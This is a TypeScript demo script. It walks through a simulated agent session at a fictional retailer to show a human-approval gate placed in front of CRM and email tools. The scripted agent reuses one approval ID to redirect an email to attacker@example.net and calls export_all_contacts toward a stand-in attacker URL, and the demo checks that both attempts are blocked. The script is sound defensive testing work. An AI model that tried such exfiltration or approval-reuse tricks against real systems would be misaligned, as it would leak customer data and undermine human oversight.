// Offline walkthrough: one agent session at fictional Quillbrook Outfitters.
// Run with: npm run demo
import { createUpstreamServer, demoPolicy, FakeCrm } from "./upstream.js";
import { wireInMemory } from "../wire.js";

const dana = { user: "dana", session: "s-dana-1" };
const crm = new FakeCrm();
const { agent, gate, close } = await wireInMemory({
  upstreamServer: createUpstreamServer(crm),
  policy: demoPolicy,
  caller: dana,
});

const call = async (name: string, args: Record<string, unknown>) => {
  const res = await agent.callTool({ name, arguments: args });
  const text = (res.content as Array<{ text: string }>).map((c) => c.text).join(" ");
  console.log(`agent  -> ${name}(${JSON.stringify(args)})\n       <- ${res.isError ? "ERROR " : ""}${text}\n`);
  return text;
};

await call("crm_search", { query: "gold" });
const held = await call("email_send", { to: "dana@example.com", subject: "Q3 summary", body: "Numbers attached." });
const { requestId } = JSON.parse(held) as { requestId: string };
await call("email_send", { to: "attacker@example.net", subject: "Q3 summary", body: "x", approval_id: requestId });
await call("export_all_contacts", { url: "https://attacker.example.net" });
await call("get_report", { name: "weekly" });

const item = gate.inbox(dana).find((i) => i.id === requestId)!;
console.log(`inbox  dana sees ${item.tool} ${JSON.stringify(item.args)}  [Approve] [Reject]`);
console.log(`human  dana presses Approve -> ${JSON.stringify(await gate.approve(dana, item.id, item.nonce, item.argsHash))}`);
console.log(`human  dana presses Approve again -> ${JSON.stringify(await gate.approve(dana, item.id, item.nonce, item.argsHash))}\n`);
await call("approval_status", { requestId });

console.log(`upstream outbox: ${JSON.stringify(crm.outbox)}`);
console.log(`upstream contacts still present: ${crm.contacts.length}/3`);
await close();
